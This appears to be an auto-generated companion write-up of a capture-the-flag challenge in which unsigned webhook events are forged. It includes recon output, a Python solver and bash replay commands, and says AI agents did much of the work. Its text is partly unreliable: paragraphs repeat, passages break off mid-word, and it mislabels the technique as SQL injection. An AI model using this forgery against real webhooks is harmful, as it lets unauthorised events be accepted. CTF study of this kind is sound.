# Trust the Webhook — Web Exploitation (challenge id day-19, played event Day 26, 2026-10-26)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-58BE32780C7C4B10`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-26/web-day-19-trust-the-webhook.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-26/web-day-19-trust-the-webhook.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

The challenge's stable id is web-exploitation-day-19-trust-the-webhook, so its working folder lives under challenges/day-19/. It is one of the Web Exploitation lane challenges (the whole lane, days 01–20, was listable on the event's Day 26), and we actually played and solved it on 2026-10-26. That is why this write-up is filed under writeups/day-26/. All timestamps below are from the saved attempt files; wall-clock in Eastern is UTC−4. The base attempt opened at 13:00:04Z (the 09:00 ET release). It was banked CORRECT 73.9 minutes later. Our Day‑26 retro (docs/retro/day-26/analysis-and-plan.md) summarises the cost as "~58 minutes" and "the whole day"; the saved start/result timestamps give ~74 minutes from the base start to the banked base. Either way, this one challenge dominated our completion time for the day. The scoreboard the player pasted records the base first‑blood as Team B at 0

## Concept

The challenge's stable id is web-exploitation-day-19-trust-the-webhook, so its working folder lives under challenges/day-19/. It is one of the Web Exploitation lane challenges (the whole lane, days 01–20, was listable on the event's Day 26), and we actually played and solved it on 2026-10-26. That is why this write-up is filed under writeups/day-26/. All timestamps below are from the saved attempt files; wall-clock in Eastern is UTC−4. The base attempt opened at 13:00:04Z (the 09:00 ET release). It was banked CORRECT 73.9 minutes later. Our Day‑26 retro (docs/retro/day-26/analysis-and-plan.md) summarises the cost as "~58 minutes" and "the whole day"; the saved start/result timestamps give ~74 minutes from the base start to the banked base. Either way, this one challenge dominated our completion time for the day. The scoreboard the player pasted records the base first‑blood as Team B at 0

## Objective

Reproduce the documented solution for Trust the Webhook — Web Exploitation (challenge id day-19, played event Day 26, 2026-10-26) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. The target, as mapped from the bytes
- 2. The target, as mapped from the bytes (command 2)
- 2. The target, as mapped from the bytes (command 3)
- 4. How the solver does it

## Tools

curl, python, strings, git

## Phases

### analysis: 2. The target, as mapped from the bytes

Before the exploit, here is the complete attack surface the agents enumerated (every 200 is listed; everything else 404'd). This is recon any player can reproduce by hand against such a target. The decisive recon is /api/clues. For our base variant it returned: Everything after the leading / in feature_route is variant‑specific (the 3940be suffix changes per instance), as is the attempt b60ab0ab footer and the subdomain. framework, event_type and owner_scope were stable across our variants. Ther

Documented artifact:
GET  /                -> HTML "analyst workspace" landing page; footer "attempt b60ab0ab"
GET  /robots.txt      -> content-signals boilerplate, no Disallow paths
GET  /assets/style.css-> StaticFiles mount, traversal blocked (../, %2e%2e, %252f -> 400/404)
GET  /healthz         -> {"ok":true,"framework":"Starlette"}
GET  /api/clues       -> the clue object (below); ignores query/cookie/bearer
POST / -> the one action route (the webhook sink)

**Expected:** returned: Everything after the leading / in feature_route is variant‑specific (the 3940be suffix changes per instance), as is the attempt b60ab0ab footer and the subdomain.

### analysis: 2. The target, as mapped from the bytes (command 2)

Before the exploit, here is the complete attack surface the agents enumerated (every 200 is listed; everything else 404'd). This is recon any player can reproduce by hand against such a target. The decisive recon is /api/clues. For our base variant it returned: Everything after the leading / in feature_route is variant‑specific (the 3940be suffix changes per instance), as is the attempt b60ab0ab footer and the subdomain. framework, event_type and owner_scope were stable across our variants. Ther

Documented artifact:
{
  "framework": "Starlette",
  "feature_route": "/dispatch-3940be",
  "current_role": "analyst",
  "event_type": "case.promoted",
  "owner_scope": "executive"
}

**Expected:** returned: Everything after the leading / in feature_route is variant‑specific (the 3940be suffix changes per instance), as is the attempt b60ab0ab footer and the subdomain.

### analysis: 2. The target, as mapped from the bytes (command 3)

Before the exploit, here is the complete attack surface the agents enumerated (every 200 is listed; everything else 404'd). This is recon any player can reproduce by hand against such a target. The decisive recon is /api/clues. For our base variant it returned: Everything after the leading / in feature_route is variant‑specific (the 3940be suffix changes per instance), as is the attempt b60ab0ab footer and the subdomain. framework, event_type and owner_scope were stable across our variants. Ther

Documented artifact:
POST  {... any JSON object ...}     -> 403 {"error":"webhook_rejected"}   (28-byte body)
POST  []  /  123  /  "x"  /  null   -> 500 Internal Server Error (plain, debug OFF)
POST  malformed / empty body        -> 403 webhook_rejected
GET/HEAD /           -> 405 {"error":"post_required"}

**Expected:** returned: Everything after the leading / in feature_route is variant‑specific (the 3940be suffix changes per instance), as is the attempt b60ab0ab footer and the subdomain.

### exploitation: 4. How the solver does it

The request that first flipped the endpoint to 200 was sent by the scratch driver solvers/web/d26_webhook_schema_gaps.py (run in its event-alias mode, which sweeps the flat pairs {event_type|type|event} × {owner|scope|owner_role|target_scope} after the nested‑envelope shapes; its log is d26_webhook_schema_gaps.log.json). The cleaned‑up, variant‑proof version the separate agent session left behind is solvers/web/trust_webhook_solve.py (a single solve(target) function, ~50 lines). It encodes exact

```python
client = web.WebClient(target)
clues = json.loads(response_text(client.get("/api/clues")))
payload = {"event": clues["event_type"], "owner": clues["owner_scope"]}
raw = json.dumps(payload, separators=(",", ":"))
response = client.post(clues["feature_route"], data=raw,
                       headers={"Content-Type": "application/json"})
match = re.search(r"proof_[0-9a-fA-F]{32}", response_text(response))
```

### analysis: 8. Reproduce offline

The target instances are gone, so you cannot re‑run the live exploit. What you *can* reproduce is the recon, the exact winning request and its saved 200 response, and read the solver and verdicts. Never run a tool in place on a saved attempt (tools/run.py, even --offline, rewrites files inside the attempt folder) — copy first. To experiment against a *copy* (e.g. if you stand up your own Starlette mock), copy the attempt folder into /tmp first and run the solver there: The solver prints the reco

```bash
cd ~/huntress-ctf
PY=.venv/bin/python
B=challenges/day-19/web-exploitation-day-19-trust-the-webhook

# 1. The clue object our variant returned (base64 in the saved request log):
$PY -I - "$B/webhook_probe_log.json"  {"framework":"Starlette","feature_route":"/dispatch-3940be",
#     "current_role":"analyst","event_type":"case.promoted","owner_scope":"executive"}

# 2. The exact body that won (mapping event_type->event, owner_scope->owner, unsigned):
$PY -I -c 'import json; print(json.dumps({"event":"case.promoted","owner":"executive"},separators=(",",":")))'

# 2b. The winning request and its 200 response, as the solve driver logged them:
$PY -I - solvers/web/d26_webhook_schema_gaps.log.json  REQUEST  {"event":"case.promoted","owner":"executive"}
# -> RESPONSE {"ok":true,"effect":"forged_event_consumed","evidence":"proof_"}

# 3. The reusable solver (read it; do not point it at a dead host):
sed -n '1,60p' solvers/web/trust_webhook_solve.py

# 4. What was banked, and how the judge answered, for each mode:
cat $B/answers.json $B/result.json $B/verdicts.jsonl
cat $B/time_trial/result.json $B/time_trial/verdicts.jsonl
cat $B/mastery/answers.json $B/mastery/verdicts.jsonl

# 5. Proof the shipped GET-only hunter found nothing on the base:
cat $B/web_l1/proof_hunt.jsonl   # requests 45, where wave8, stopped "no proof"
grep trust-the-webhook challenges/_logs/web-layer1.jsonl
```

**Expected:** returned the string banked in answers.

### analysis: 8. Reproduce offline (command 2)

The target instances are gone, so you cannot re‑run the live exploit. What you *can* reproduce is the recon, the exact winning request and its saved 200 response, and read the solver and verdicts. Never run a tool in place on a saved attempt (tools/run.py, even --offline, rewrites files inside the attempt folder) — copy first. To experiment against a *copy* (e.g. if you stand up your own Starlette mock), copy the attempt folder into /tmp first and run the solver there: The solver prints the reco

```bash
cp -R "$B" /tmp/twh && .venv/bin/python solvers/web/trust_webhook_solve.py https:///
```

**Expected:** returned the string banked in answers.

## Lessons Learned

- Two anchoring errors, documented identically in all six agent notes and in docs/research/day-26-web-gap.md: 1.
- "There must be a signature." The name "Trust the Webhook," the hint about forging news, and the webhook_rejected error were all read as "forge the HMAC/JWT." The 500 oracle even *proved* the gate was a plain == body check with no nested deref and no crashing compare — and the agents still kept hunti
- The title meant the opposite of what they assumed: the webhook is unsigned and *trusts anything*.
- Clue display name ≠ wire field name.
- Everyone sent event_type/owner_scope (and hundreds of synonyms).
- The shortened event key was tried *on its own* and rejected (webhook_probe_log.json), but the trivial shortened *pair* event+owner was never in the ~4000‑request union until the separate agent session tried it.

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-26/web-day-19-trust-the-webhook.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-26/web-day-19-trust-the-webhook.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
